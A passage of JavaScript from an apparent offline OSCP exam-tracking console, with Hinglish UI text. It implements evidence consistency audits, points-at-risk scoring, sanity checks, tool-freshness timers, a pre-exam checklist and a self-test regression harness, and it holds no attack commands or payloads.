 if(placeholders.length)add(1,'Report material me unresolved placeholder/TODO bacha hai',[...new Set(placeholders)].slice(0,12).join(', '));
 const proofItems=evidenceVault.filter(e=>e.targetId===t.id&&(e.kind==='proof'||e.kind==='local-proof'));
 if((t.status.local||t.status.foothold)&&!proofItems.some(e=>e.kind==='local-proof'))add(1,'Evidence Vault me koi local-proof file registered nahi hai','Local evidence file/screenshot register/hash karo taaki manifest closure state se match kare.');
 if((t.status.privesc||t.status.proof)&&!proofItems.some(e=>e.kind==='proof'))add(0,'Koi proof-class evidence file registered nahi hai','Root/SYSTEM record hai par Evidence Vault me koi proof-class entry nahi hai.');
 if(proofItems.some(e=>!e.ipVisible))add(1,'Proof-class evidence me target IP visibility confirm nahi hai','Evidence Vault me proof/local-proof entries hain jahan IP-visible confirm nahi hai.');
 if(proofItems.some(e=>!e.proofVisible))add(1,'Proof-class evidence me proof visibility confirm nahi hai','Evidence Vault me proof/local-proof entries hain jahan proof-visible confirm nahi hai.');
 if((t.journal||[]).length===0)add(2,'Command Journal khaali hai','Transcript/history import karo taaki reporting yaad par depend na kare.');
 const cov=coverageStats(t);if(cov.total&&cov.pct<60&&t.stage!=='complete')add(2,'Service coverage abhi bhi kam hai',`Minimum service coverage hai ${cov.pct}%. Agar strong validated path hai to ye theek ho sakta hai; warna obvious enumeration abhi bhi missing ho sakti hai.`);
 if(!a.length)add(9,'Koi deterministic consistency problem nahi mili','Phir bhi screenshots, flag submissions, control-panel state aur official reporting requirements manually verify karo.');
 return a.sort((x,y)=>x.p-y.p);
}
function bankability(t){
 if(!t)return 0;let score=100;const issues=consistencyAudit(t);issues.forEach(x=>{if(x.p===0)score-=25;else if(x.p===1)score-=12;else if(x.p===2)score-=5});return Math.max(0,score);
}
function pointsAtRisk(){
 const total=targets.reduce((n,t)=>n+(+t.pointsAwarded||0),0),atRisk=targets.filter(t=>(+t.pointsAwarded||0)>0&&closureItems(t).some(x=>!x.ok)).reduce((n,t)=>n+(+t.pointsAwarded||0),0),completeRisk=targets.filter(t=>t.stage==='complete'&&consistencyAudit(t).some(x=>x.p===0)).length,unbanked=targets.filter(t=>(t.status.foothold||t.status.privesc)&&closureItems(t).some(x=>!x.ok)).length;
 return {total,atRisk,completeRisk,unbanked};
}
function renderAuditSelectors(){const s=$('#auditTarget'),opts=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('');if(s){s.innerHTML=opts||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||''}}
function renderAudit(){
 renderAuditSelectors();const t=activeTarget(),root=$('#auditIssues');if(!t||!root)return;const issues=consistencyAudit(t),score=bankability(t),risk=pointsAtRisk();
 $('#auditScore').textContent=score+'%';$('#auditScoreText').textContent=score>=90?'Bankability strong hai. Submissions/screenshots ek baar aur manually verify karo.':score>=65?'Usable hai, par aage badhne se pehle high-priority inconsistencies theek karo.':'Is target ko abhi safely banked mat gino.';
 $('#auditRiskSummary').innerHTML=`<div><b>${risk.total}</b><br><span class="tiny">recorded awarded points</span></div><div><div><b>${risk.atRisk}</b><br><span class="tiny">adhoore closure wale points</span></div><div><b>${risk.unbanked}</b><br><span class="tiny">poori tarah bank na hue foothold/root targets</span></div><div><b>${risk.completeRisk}</b><br><span class="tiny">P0 inconsistency wale complete targets</span></div>`;
 /* #913: each issue is a button that jumps to its report section in the preview. */
 const auditJump=t=>{const map=[['Awarded points','## Evidence Gate'],['marked complete','## Evidence Gate'],['another known target IP','## Target'],['IP is missing','## Target'],['title/finding is empty','# '],['Reproduction command section khaali hai','## Exact Commands / Reproduction'],['placeholder/TODO','TODO'],['local-proof file','## Evidence / Screenshots'],['proof-class evidence file','## Evidence / Screenshots'],['IP visibility','## Evidence / Screenshots'],['proof visibility','## Evidence / Screenshots'],['Command Journal khaali hai','## Exact Commands / Reproduction'],['Service coverage abhi bhi kam hai','## Enumeration / Key Findings']];for(const [k,v] of map)if(String(t||'').includes(k))return v;return ''};
 root.innerHTML=issues.map(x=>x.p===9?`<div class="auditIssue ok"><b>${esc(x.title)}</b><div class="tiny">${esc(x.why)}</div></div>`:`<button type="button" class="auditIssue p${x.p}" data-jump="${esc(auditJump(x.title))}"><b>${esc(x.title)}</b><div class="tiny">${esc(x.why)}</div><div class="tiny">Report section par jao →</div></button>`).join('');
 $$('#auditIssues [data-jump]').forEach(b=>b.onclick=()=>{switchView('reportsView');renderReport();const pv=$('#reportPreview');if(!pv)return;const needle=b.dataset.jump||'';let i=needle?pv.value.indexOf(needle):0;if(i<0)i=0;const end=pv.value.indexOf('\n',i);pv.focus();try{pv.setSelectionRange(i,end<0?pv.value.length:end)}catch(_){}});
 $('#auditKnownTargets').innerHTML=targets.map(x=>`<button class="${x.id===t.id?'active':''}" data-at="${esc(x.id)}">${esc(targetLabel(x))}</button>`).join('');$$('#auditKnownTargets [data-at]').forEach(b=>b.onclick=()=>{setActiveTarget(b.dataset.at);renderAudit()});
}
$('#auditTarget').onchange=e=>{setActiveTarget(e.target.value);renderAudit()};
$('#auditOpenReport').onclick=()=>switchView('reportsView');

/* Operator enhancements */
function parkDecision(t){
 if(!t)return{go:false,title:'Koi target nahi',why:'Target add/select karo.'};
 const q=attentionQueue(t),p0=q.some(x=>x.p===0),high=(t.findings||[]).some(f=>f.confidence==='high')||hypothesisTemplates(t).some(h=>h.rank===1&&['queued','validating'].includes(hypothesisState(t,h.id)));
 const age=Math.floor((Date.now()-(t.lastActivity||Date.now()))/60000),rot=+expertPrefs.rotation||30;
 const exact=(t.next||[]).filter(Boolean).length>0;
 if(p0)return{go:false,title:'ABHI PARK MAT KARO',why:'Pehle evidence/points bank karo. P0 closure kaam bacha hai.'};
 if(high&&exact)return{go:false,title:'EK VALIDATION JAARI RAKHO',why:'High-signal path hai aur tumhare paas explicit agla action hai. Wo prerequisite validate karo, phir reassess karo.'};
 if(age>=rot&&!exact)return{go:true,title:'ROTATE / PARK KARO',why:`Koi recorded state change nahi hua, ${age} minutes se, aur koi explicit agla action likha nahi hai.`};
 if(!high&&uncoveredServices(t).length===0)return{go:true,title:'PARK KARNA THEEK HAI',why:'Koi high-signal path nahi bacha aur minimum imported-service coverage me koi obvious gap nahi hai.'};
 return{go:false,title:'METHOD SE JAARI RAKHO',why:'Ya coverage debt bacha hai ya concrete hypothesis. Ek baar me ek evidence dene wala action karo.'};
}
function renderOperatorV12(){
 const t=activeTarget();if(!t)return;
 const hyps=hypothesisTemplates(t).filter(h=>!['killed','parked'].includes(hypothesisState(t,h.id))).slice(0,4);
 $('#operatorHypotheses').innerHTML=hyps.length?hyps.map(h=>`<div class="corrItem ${h.rank===1?'hot':''}"><b>${esc(h.title)}</b> ${hypBadge(hypothesisState(t,h.id))}<br><span class="tiny">Agla step: ${esc(h.next)}</span></div>`).join(''):'<span class="muted">Koi ranked hypothesis nahi hai. Coverage poori karo ya concrete evidence mark karo.</span>';
 const pd=parkDecision(t);$('#operatorParkGate').innerHTML=`<div class="${pd.go?'parkYes':'parkNo'}">${esc(pd.title)}</div><div class="tiny" style="margin-top:6px">${esc(pd.why)}</div>`;
 const r=pointsAtRisk();$('#operatorPointsRisk').innerHTML=`<div><b>${r.total}</b><br><span class="tiny">awarded</span></div><div><b>${r.atRisk}</b><br><span class="tiny">risk par hain</span></div><div><b>${r.unbanked}</b><br><span class="tiny">unbanked targets</span></div><div><b>${r.completeRisk}</b><br><span class="tiny">complete + P0 issue</span></div>`;
}
const v12OperatorBase=renderOperator;renderOperator=function(){v12OperatorBase();renderOperatorV12()};

/* Report audit summary */
function renderReportConsistency(){const root=$('#reportConsistencySummary'),t=activeTarget();if(!root||!t)return;const is=consistencyAudit(t),p0=is.filter(x=>x.p===0).length,p1=is.filter(x=>x.p===1).length;root.innerHTML=`Bankability <b>${bankability(t)}%</b> · P0: <b>${p0}</b> · P1: <b>${p1}</b> <button class="btn" id="openAuditFromReport">Audit kholo →</button>`;$('#openAuditFromReport').onclick=()=>switchView('auditView')}
const v12ReportBase=renderReport;renderReport=function(){v12ReportBase();renderReportConsistency()};

/* Session state */
const v12SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v12SessionBase(includeSecrets);o.app='OSCP-V13';o.version=12;return o};
const v12RestoreBase=restoreV9Payload;restoreV9Payload=function(o){v12RestoreBase(o);targets=targets.map(upgradeV12Target);renderAllV12()};

function renderAllV12(){renderAllV11();renderHypSelectors();renderHypotheses();renderCorrelation();renderAudit();renderOperatorV12();renderReportConsistency()}
const v12Switch=switchView;switchView=function(id){v12Switch(id);if(id==='hypothesisView')renderHypotheses();if(id==='correlationView')renderCorrelation();if(id==='auditView')renderAudit()};

/* ===== V13 Battle-Tested: sanity / regression / freshness ===== */
window.__OSCP_CORE_STAGE__='v13';
const V13_RULE_DEFAULT='2026-09-23';
const V13_TOOL_SNAPSHOTS=[
 {name:'NetExec / nxc',verified:'2026-09-16',tag:'[CREDS:FANOUT]',maxDays:90},
 {name:'BloodHound CE',verified:'2026-09-16',tag:'[AD:BLOODHOUND]',maxDays:90},
 {name:'Impacket Kali wrappers',verified:'2026-09-16',tag:'[AD:KERBEROS]',maxDays:90},
 {name:'Certipy command family',verified:'2026-09-16',tag:'[AD:ADCS]',maxDays:60},
 {name:'Ligolo-ng v0.9.1 managed syntax',verified:'2026-09-16',tag:'[PIVOT:LIGOLO]',maxDays:60},
 /* R2-929: the tooling desk itself is a watchdog item, so its 3 Oct 2026
    review ages visibly instead of sitting as a stale line on the desk. */
 {name:'Tooling desk — Best Tools 2026 (penelope, RustHound-CE, smbclient-ng, RustScan)',verified:'2026-10-03',tag:'[TOOLING:2026]',maxDays:90}
];
let freshnessState=safeStoredRecord(STORE+'freshness',{rulesVerified:V13_RULE_DEFAULT});
let preExamState=safeStoredRecord(STORE+'preExam',{});
let regressionResults=[];

function upgradeV13Target(t){return upgradeV12Target(t)}
targets=targets.map(upgradeV13Target);

/* R2 #476 (3 Dec 2026): the v12 → v13 legacy migration block was deleted —
   state-migration.js runs first and already migrates v12 state to v16. */

/* Missed-edge detector */
function sanityIssues(t){
 const out=[],add=(p,title,why,action='',tag='')=>out.push({p,title,why,action,tag});
 if(!t)return out;
 const ps=portSet(t),dcLike=ps.has(53)&&ps.has(88)&&ps.has(389)&&ps.has(445),web=(t.ports||[]).some(p=>p.state!=='closed'&&canonicalServiceName(p)==='WEB');
 if(dcLike&&!['dc','ad-member'].includes(t.role))add(1,'DC-like service cluster hai par role AD/DC nahi hai','53 + 88 + 389 + 445 strongly AD/DC context dikhata hai.','AD methodology par jao aur domain/DC/DNS/time verify karo.','[AD:FLOW]');
 if(web&&!hasSignal(t,'web'))add(2,'Web ports imported hain par Web surface signal missing hai','Workspace state exposed web surface ko kam dikha raha hai.','Web signal mark karo aur minimum web coverage poori karo.','[WEB:ENUM]');
 if((ps.has(445)||ps.has(5985)||ps.has(3389)||ps.has(22))&&credentials.length&&credentialDebts().some(d=>d.t.id===t.id))add(1,'Credential material hai par relevant service(s) untested hain','Ek credential reachable service ke paas pada hai, bina recorded validation result ke.','Credential Debt kholo aur sabse high-value test clear karo.','[CREDS:FANOUT]');
 if(t.status.privesc&&!t.status.proof)add(0,'PrivEsc/root state hai par proof bank nahi hua','Technical objective achieve ho gaya hoga, par proof closure adhoora hai.','Attack roko aur proof submission/evidence abhi poora karo.','[EVIDENCE:PACKET]');
 if(t.status.local&&!t.status.foothold)add(1,'local.txt state exists hai par foothold state nahi hai','State model contradictory hai; local proof ka matlab aam taur par foothold hota hai.','Automation par bharosa karne se pehle workspace state theek karo.','[EVIDENCE:PACKET]');
 if(t.status.proof&&!t.status.privesc)add(1,'proof.txt state exists hai par privesc state nahi hai','State model keh raha hai ki proof bina privileged access ke mil gaya.','Target state / evidence relationship theek karo.','[EVIDENCE:PACKET]');
 if((+t.pointsPossible||0)>0&&(+t.pointsAwarded||0)>(+t.pointsPossible||0))add(0,'Awarded points exceed possible points se zyada hain','Exam board state andar se inconsistent hai.','Points-at-risk calculations use karne se pehle board theek karo.','');
 if((t.findings||[]).some(f=>f.confidence==='exploited')&&!(t.path||[]).some(p=>p.result==='success'))add(1,'Exploited finding has no successful attack-path step record hai','Tumne exploitation record kiya par wo path preserve nahi kiya jis se ye hua.','Context fresh hai tabhi successful path step add karo.','');
 const proven=Object.entries(t.hypothesisState||{}).filter(([,v])=>v==='proven').map(([k])=>k);
 if(proven.length&&!((t.path||[]).some(p=>p.result==='success')||t.status.foothold||t.status.privesc))add(1,'Hypothesis marked proven hai par access/path state change nahi hua','“Proven” ka matlab evidence, access, ya successful controlled primitive hona chahiye.','Resulting path/evidence record karo ya hypothesis state downgrade karo.','');
 const validCred=credentials.some(c=>V7_SERVICES.some(s=>['valid','admin'].includes(c.checks?.[t.id+'|'+s])));
 if(validCred&&!hasSignal(t,'creds'))add(2,'Validated credential state hai par credential signal missing hai','Signal absent hai, isliye decision engine credential reuse ko kam priority de sakta hai.','Credential signal mark karo / debt queue phir render karo.','[CREDS:FANOUT]');
 if(t.role==='dc'&&!dcLike)add(2,'Target DC marked hai par classic DC service cluster adhoora hai','Ye valid ho sakta hai, par verify karo ki role doosre target se copy nahi hua.','Asli host/domain evidence se domain role confirm karo.','[AD:FLOW]');
 if(t.stage==='complete'&&bankability(t)<90)add(0,'Target complete marked hai par bankability kam hai',`Current bankability hai ${bankability(t)}%.`,'Ise ginne se pehle Report Consistency kholo aur P0/P1 issues theek karo.','');
 if((t.ports||[]).length&&coverageStats(t).total&&coverageStats(t).pct===0)add(1,'Services imported hain par koi minimum coverage detect nahi hui','Tumhara journal/state minimum per-service checks me se koi nahi dikha raha.','Deeper exploitation se pehle sirf missing minimum checks chalao.','');
 if((t.path||[]).some(p=>p.type==='lateral'&&p.result==='success')&&!hasSignal(t,'internal'))add(2,'Successful lateral/pivot path hai par internal-network signal nahi hai','Decision engine nayi attack surface ko priority dene me fail ho sakta hai.','Internal/pivot signal mark karo aur naya host/network phir enumerate karo.','[PIVOT:FLOW]');
 if(!out.length)add(9,'Koi deterministic contradiction nahi mili','Ye sanity check hai, ye proof nahi ki enumeration ya reasoning poori hai.','','');
 return out.sort((a,b)=>a.p-b.p);
}
function renderSanitySelectors(){
 const s=$('#sanityTarget');if(!s)return;s.innerHTML=targets.map(t=>`<option value="${esc(t.id)}">${esc(targetLabel(t))}</option>`).join('')||'<option value="">Koi target nahi</option>';s.value=activeTargetId||targets[0]?.id||'';
}
function renderSanity(){
 renderSanitySelectors();const t=activeTarget(),issues=sanityIssues(t),root=$('#sanityBody');if(!root||!t)return;
 const p0=issues.filter(x=>x.p===0).length,p1=issues.filter(x=>x.p===1).length,p2=issues.filter(x=>x.p===2).length;
 $('#sanityMetrics').innerHTML=`<div><b>${p0}</b><br><span class="tiny">P0 contradictions</span></div><div><b>${p1}</b><br><span class="tiny">P1 missed edges</span></div><div><b>${p2}</b><br><span class="tiny">P2 consistency hints</span></div><div><b>${coverageStats(t).pct}%</b><br><span class="tiny">minimum coverage</span></div>`;
 root.innerHTML=issues.map(x=>`<div class="sanityCard"><div class="sanityIssue ${x.p===9?'ok':'p'+x.p}"><div class="row" style="justify-content:space-between"><b>${esc(x.title)}</b><span class="chip">${x.p===9?'OK':'P'+x.p}</span></div><div class="tiny" style="margin-top:5px">${esc(x.why)}</div>${x.action?`<div style="margin-top:7px"><b>Karo:</b> ${esc(x.action)}</div>`:''}${x.tag?`<button class="btn sanityTag" data-tag="${esc(x.tag)}" style="margin-top:7px">${esc(x.tag)}</button>`:''}</div></div>`).join('');
 $$('.sanityTag').forEach(b=>b.onclick=()=>{$('#globalSearch').value=b.dataset.tag;switchView('searchView');renderSearch(b.dataset.tag)});
}
$('#sanityTarget').onchange=e=>{setActiveTarget(e.target.value);renderSanity()};
$('#sanityOpenWorkspace').onclick=()=>switchView('workspaceView');

/* Freshness */
function utcDay(s){const d=new Date(s+'T00:00:00Z');return Number.isNaN(+d)?null:d}
function ageDays(s){const d=utcDay(s);return d?Math.max(0,Math.floor((Date.now()-d.getTime())/86400000)):99999}
function freshnessLevel(age,max){return age<=Math.floor(max/2)?'good':age<=max?'warn':'bad'}
function freshnessHTML(name,verified,max,detail=''){
 const age=ageDays(verified),level=freshnessLevel(age,max),pct=Math.min(100,age/max*100);
 return `<div class="freshItem"><div class="row" style="justify-content:space-between"><b>${esc(name)}</b><span class="guardStatus ${level==='good'?'ok':level==='warn'?'warn':'bad'}">${age}d purana</span></div><div class="tiny">Verified ${esc(verified)} · warning threshold ${max} din${detail?' · '+esc(detail):''}</div><div class="freshBar" style="margin-top:7px"><div class="fresh${level[0].toUpperCase()+level.slice(1)}" style="width:${pct}%"></div></div></div>`;
}
const PRE_EXAM_ITEMS=[
 ['rules','Official OffSec Exam Guide/FAQ haal me phir check kiya'],
 ['validator','Built-in functional self-tests aur methodology regressions pass hue'],
 ['preflight','Kali tool preflight import/review kiya'],
 ['scope','Scope allowlist configured hai'],
 ['lhost','Sahi VPN/LHOST configured hai'],
 ['backup','Encrypted session backup test kiya'],
 ['browser','Console proctored exam host par offline khula'],
 ['devices','Phone/tablet/doosre electronic devices hataye ya door rakhe; koi extra unshared monitor/TV nahi'],
 ['proof','Proof/screenshot closure requirements review kiye'],
 ['clock','System clock/timezone sahi hai'],
 ['quickcard','Simple Exam / Decision Desk offline khulta hai aur searchable hai']
];
function renderFreshness(){
 const rv=freshnessState.rulesVerified||V13_RULE_DEFAULT,age=ageDays(rv);
 $('#rulesFreshness').innerHTML=freshnessHTML('OSCP+ rules / reporting requirements',rv,14,'exam se turant pehle phir check karo')+`<div class="tiny">AI/LLM prohibition, proof submission, screenshots aur tool restrictions khaas taur par rule-sensitive hain.</div>`;
 $('#toolFreshness').innerHTML=V13_TOOL_SNAPSHOTS.map(x=>freshnessHTML(x.name,x.verified,x.maxDays,x.tag)).join('');
 $('#preExamGate').innerHTML=PRE_EXAM_ITEMS.map(([k,l])=>`<label><input class="preExamCheck" data-pk="${k}" type="checkbox" ${preExamState[k]?'checked':''}> ${esc(l)}</label>`).join('');
 $$('.preExamCheck').forEach(x=>x.onchange=()=>{preExamState[x.dataset.pk]=x.checked;preExamState._changedAt=Date.now();safeStoreSet(STORE+'preExam',JSON.stringify(preExamState));renderFreshness()});if(!$('#preExamReset')){const b=document.createElement('button');b.id='preExamReset';b.className='btn';b.type='button';b.textContent='Pre-exam checklist reset karo';b.onclick=()=>{if(!confirm('Pre-exam checklist reset karun? Saare ticks clear ho jayenge.'))return;PRE_EXAM_ITEMS.forEach(([k])=>{delete preExamState[k]});preExamState._changedAt=Date.now();safeStoreSet(STORE+'preExam',JSON.stringify(preExamState));renderFreshness()};$('#preExamGate').after(b)}
 const done=PRE_EXAM_ITEMS.filter(([k])=>preExamState[k]).length,stale=age>14;
 $('#preExamSummary').innerHTML=`<b>${done}/${PRE_EXAM_ITEMS.length}</b> pre-exam checks complete hain.${stale?' <span class="guardStatus bad">RULE SNAPSHOT PURANA HAI — OFFSEC PHIR CHECK KARO</span>':''}${preExamState._changedAt?` <span class="tiny">Aakhri change ${new Date(preExamState._changedAt).toLocaleString()}</span>`:''}`;
 renderOperatorFreshness();
}
$('#freshnessMarkRules').onclick=()=>{if(!confirm('Rules snapshot verified mark karne se pehle confirm karo ki tumne current official OffSec exam guide phir check kiya hai.'))return;freshnessState.rulesVerified=new Date().toISOString().slice(0,10);freshnessState.rulesSource='OffSec exam guide';safeStoreSet(STORE+'freshness',JSON.stringify(freshnessState));preExamState.rules=true;safeStoreSet(STORE+'preExam',JSON.stringify(preExamState));renderFreshness();toast('Rule snapshot date update ho gayi — source: OffSec exam guide')};
function renderOperatorFreshness(){
 const root=$('#operatorFreshness');if(!root)return;const age=ageDays(freshnessState.rulesVerified||V13_RULE_DEFAULT),lvl=freshnessLevel(age,14),done=PRE_EXAM_ITEMS.filter(([k])=>preExamState[k]).length;
 root.innerHTML=`<div><span class="guardStatus ${lvl==='good'?'ok':lvl==='warn'?'warn':'bad'}">Rules ${age}d purane hain</span></div><div class="tiny" style="margin-top:6px">${done}/${PRE_EXAM_ITEMS.length} pre-exam gates checked hain.</div><button class="btn" id="operatorOpenFresh" style="margin-top:7px">Freshness →</button>`;$('#operatorOpenFresh').onclick=()=>switchView('freshnessView');
}

/* Real-engine regression harness */
const REGRESSION_CASES=[
 {name:'Root mila par proof bank nahi hua',expect:'attention:Proof evidence abhi bank karo',target:{ip:'10.0.0.1',role:'linux',stage:'evidence',status:{tcp:true,foothold:true,privesc:true,proof:false},signals:['linux-shell'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'attention',contains:'Proof evidence abhi bank karo'},
 {name:'Linux sudo clue rank-1 hypothesis banata hai',expect:'hypothesis:[LINUX:SUDO]',target:{ip:'10.0.0.2',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','sudo'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'hyp',contains:'[LINUX:SUDO]'},
 {name:'Custom SUID rank-1 hypothesis banata hai',expect:'hypothesis:[LINUX:SUID]',target:{ip:'10.0.0.3',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','suid'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'hyp',contains:'[LINUX:SUID]'},
 {name:'SeImpersonate rank-1 hypothesis banata hai',expect:'hypothesis:[WIN:SEIMPERSONATE]',target:{ip:'10.0.0.4',role:'windows',status:{tcp:true,foothold:true},signals:['windows-shell','seimp'],ports:[{port:5985,proto:'tcp',state:'open',service:'wsman'}]},check:'hyp',contains:'[WIN:SEIMPERSONATE]'},
 {name:'Galat role wale DC-like ports pakde jate hain',expect:'sanity:DC-like service cluster',target:{ip:'10.0.0.5',role:'windows',status:{tcp:true},signals:[],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'sanity',contains:'DC-like service cluster'},
 {name:'Bina web signal wala web port pakda jata hai',expect:'sanity:Web ports imported',target:{ip:'10.0.0.6',role:'unknown',status:{tcp:true},signals:[],ports:[{port:80,proto:'tcp',state:'open',service:'http'}]},check:'sanity',contains:'Web ports imported'},
 {name:'Missing closure wala complete target P0 hai',expect:'audit:marked complete',target:{ip:'10.0.0.7',role:'linux',stage:'complete',status:{tcp:true,foothold:true,privesc:true},signals:['linux-shell'],ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'audit',contains:'marked complete'},
 {name:'Possible se zyada points pakde jate hain',expect:'sanity:Awarded points exceed possible',target:{ip:'10.0.0.8',role:'unknown',pointsPossible:10,pointsAwarded:20,status:{tcp:true},signals:[],ports:[]},check:'sanity',contains:'Awarded points exceed possible'},
 {name:'Bina access wali proven hypothesis pakdi jati hai',expect:'sanity:Hypothesis marked proven',target:{ip:'10.0.0.9',role:'linux',status:{tcp:true},signals:['sudo'],hypothesisState:{sudo:'proven'},ports:[{port:22,proto:'tcp',state:'open',service:'ssh'}]},check:'sanity',contains:'Hypothesis marked proven'},
 {name:'Internal signal pivot hypothesis banata hai',expect:'hypothesis:[PIVOT:FLOW]',target:{ip:'10.0.0.10',role:'pivot',status:{tcp:true,foothold:true},signals:['internal'],ports:[]},check:'hyp',contains:'[PIVOT:FLOW]'},
 {name:'BloodHound signal ACL hypothesis banata hai',expect:'hypothesis:[AD:ACL]',target:{ip:'10.0.0.11',role:'dc',status:{tcp:true},signals:['bloodhound'],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'hyp',contains:'[AD:ACL]'},
 {name:'AD CS signal ADCS hypothesis banata hai',expect:'hypothesis:[AD:ADCS]',target:{ip:'10.0.0.12',role:'dc',status:{tcp:true},signals:['adcs'],ports:[53,88,389,445].map(port=>({port,proto:'tcp',state:'open',service:''}))},check:'hyp',contains:'[AD:ADCS]'},
 {name:'P0 ke saath root park nahi hota',expect:'park:DO NOT PARK',target:{ip:'10.0.0.13',role:'windows',status:{tcp:true,foothold:true,privesc:true,proof:false},signals:['windows-shell'],ports:[{port:5985,proto:'tcp',state:'open',service:'wsman'}]},check:'park',contains:'DO NOT PARK'},
 {name:'Kam imported coverage audit me dikhti hai',expect:'audit:coverage abhi bhi kam hai',target:{ip:'10.0.0.14',role:'web',status:{tcp:true},signals:['web'],ports:[{port:80,proto:'tcp',state:'open',service:'http'},{port:22,proto:'tcp',state:'open',service:'ssh'}],journal:[]},check:'audit',contains:'coverage abhi bhi kam hai'},
 {name:'Bina foothold wali local state contradiction hai',expect:'sanity:local.txt state exists',target:{ip:'10.0.0.15',role:'linux',status:{tcp:true,local:true,foothold:false},signals:[],ports:[]},check:'sanity',contains:'local.txt state exists'},
 {name:'Bina privesc wali proof state contradiction hai',expect:'sanity:proof.txt state exists',target:{ip:'10.0.0.16',role:'windows',status:{tcp:true,proof:true,privesc:false},signals:[],ports:[]},check:'sanity',contains:'proof.txt state exists'},
 {name:'Bina path wali exploited finding pakdi jati hai',expect:'sanity:Exploited finding has no successful',target:{ip:'10.0.0.17',role:'linux',status:{tcp:true},signals:[],findings:[{title:'x',confidence:'exploited'}],ports:[]},check:'sanity',contains:'Exploited finding has no successful'},
 {name:'Scheduled Linux signal systemd hypothesis banata hai',expect:'hypothesis:[LINUX:SYSTEMD]',target:{ip:'10.0.0.18',role:'linux',status:{tcp:true,foothold:true},signals:['linux-shell','systemd'],ports:[]},check:'hyp',contains:'[LINUX:SYSTEMD]'}
];
function regressionTarget(raw){
 const t=upgradeV13Target({id:'reg-'+Math.random(),host:'',notes:'',next:['','',''],findings:[],path:[],evidence:{},report:{title:'',foothold:'',privesc:'',commands:'',screens:'',remediation:''},journal:[],hypothesisState:{},pointsPossible:0,pointsAwarded:0,...raw});
 t.status={...(raw.status||{})};t.signals=[...(raw.signals||[])];t.ports=[...(raw.ports||[])];t.findings=[...(raw.findings||[])];t.path=[...(raw.path||[])];t.journal=[...(raw.journal||[])];t.hypothesisState={...(raw.hypothesisState||{})};return t;
}
function evaluateRegression(tc){
 const saved={targets,credentials,evidenceVault,activeTargetId};
 try{
  const t=regressionTarget(tc.target);targets=[t];credentials=[];evidenceVault=[];activeTargetId=t.id;
  let observed='';
  if(tc.check==='hyp')observed=hypothesisTemplates(t).map(x=>x.tag+' '+x.title).join(' | ');
  else if(tc.check==='audit')observed=consistencyAudit(t).map(x=>x.title).join(' | ');
  else if(tc.check==='sanity')observed=sanityIssues(t).map(x=>x.title).join(' | ');
  else if(tc.check==='park')observed=parkDecision(t).title+' '+parkDecision(t).why;
  else if(tc.check==='attention')observed=attentionQueue(t).map(x=>x.title).join(' | ');
  const pass=observed.toLowerCase().includes(tc.contains.toLowerCase());return {pass,observed};
 }finally{targets=saved.targets;credentials=saved.credentials;evidenceVault=saved.evidenceVault;activeTargetId=saved.activeTargetId}
}
function runRegressionSuite(){
 regressionResults=REGRESSION_CASES.map((tc,i)=>({...tc,...evaluateRegression(tc),i:i+1}));renderRegression();
}
function renderRegression(){
 const body=$('#regressionBody'),sum=$('#regressionSummary');if(!body||!sum)return;
 const pass=regressionResults.filter(x=>x.pass).length,fail=regressionResults.filter(x=>!x.pass).length,total=regressionResults.length||REGRESSION_CASES.length;
 sum.innerHTML=`<div><b>${total}</b><br><span class="tiny">cases</span></div><div><b>${pass}</b><br><span class="tiny">pass</span></div><div><b>${fail}</b><br><span class="tiny">fail</span></div><div><b>${regressionResults.length?Math.round(pass/total*100):0}%</b><br><span class="tiny">methodology regression</span></div>`;
 body.innerHTML=regressionResults.length?regressionResults.map(r=>`<tr><td>${r.i}</td><td><b>${esc(r.name)}</b></td><td>${esc(r.expect)}</td><td>${esc((r.observed||'').slice(0,360))}</td><td class="${r.pass?'regPass':'regFail'}">${r.pass?'PASS':'FAIL'}</td></tr>`).join(''):`<tr><td colspan="5" class="muted">Suite chalao. Ye tumhare asli targets ko haath nahi lagata.</td></tr>`;
}
$('#runRegression').onclick=runRegressionSuite;

/* Operator integrations */
function renderOperatorSanity(){
 const root=$('#operatorSanity'),t=activeTarget();if(!root||!t)return;const items=sanityIssues(t).filter(x=>x.p<9).slice(0,5);
 root.innerHTML=items.length?items.map(x=>`<div class="sanityIssue p${x.p}"><b>P${x.p} ${esc(x.title)}</b><div class="tiny">${esc(x.action||x.why)}</div></div>`).join(''):'<span class="guardStatus ok">Koi deterministic contradiction nahi mili.</span>';
}
const v13OperatorBase=renderOperator;renderOperator=function(){v13OperatorBase();renderOperatorSanity();renderOperatorFreshness()};

/* Session payload */
const v13SessionBase=sessionPayload;sessionPayload=function(includeSecrets=false){const o=v13SessionBase(includeSecrets);o.app='OSCP-V13';o.version=13;o.freshnessState=freshnessState;o.preExamState=preExamState;return o};
const v13RestoreBase=restoreV9Payload;restoreV9Payload=function(o){freshnessState=o?.freshnessState||{rulesVerified:V13_RULE_DEFAULT};preExamState=o?.preExamState||{};v13RestoreBase(o);targets=targets.map(upgradeV13Target);safeStoreSet(STORE+'freshness',JSON.stringify(freshnessState));safeStoreSet(STORE+'preExam',JSON.stringify(preExamState));renderAllV13()};

function renderAllV13(){renderAllV12();renderSanity();renderRegression();renderFreshness();renderOperatorSanity()}
const v13Switch=switchView;switchView=function(id){v13Switch(id);if(id==='sanityView')renderSanity();if(id==='regressionView')renderRegression();if(id==='freshnessView')renderFreshness()};

/* ===== V14 Exam-Hardened Layer ===== */
window.__OSCP_CORE_STAGE__='v14';
let examClock=safeStoredRecord(STORE+'examClock',{start:''});
let revertState=safeStoredRecord(STORE+'revertState',{bankUsed:0,resetUsed:false,ledger:[]});
function normalizeRevertState(v){v=plainRecord(v)?v:{};return{...v,bankUsed:Number.isFinite(+v.bankUsed)?Math.min(24,Math.max(0,+v.bankUsed)):0,resetUsed:!!v.resetUsed,ledger:Array.isArray(v.ledger)?v.ledger.filter(plainRecord):[]}}
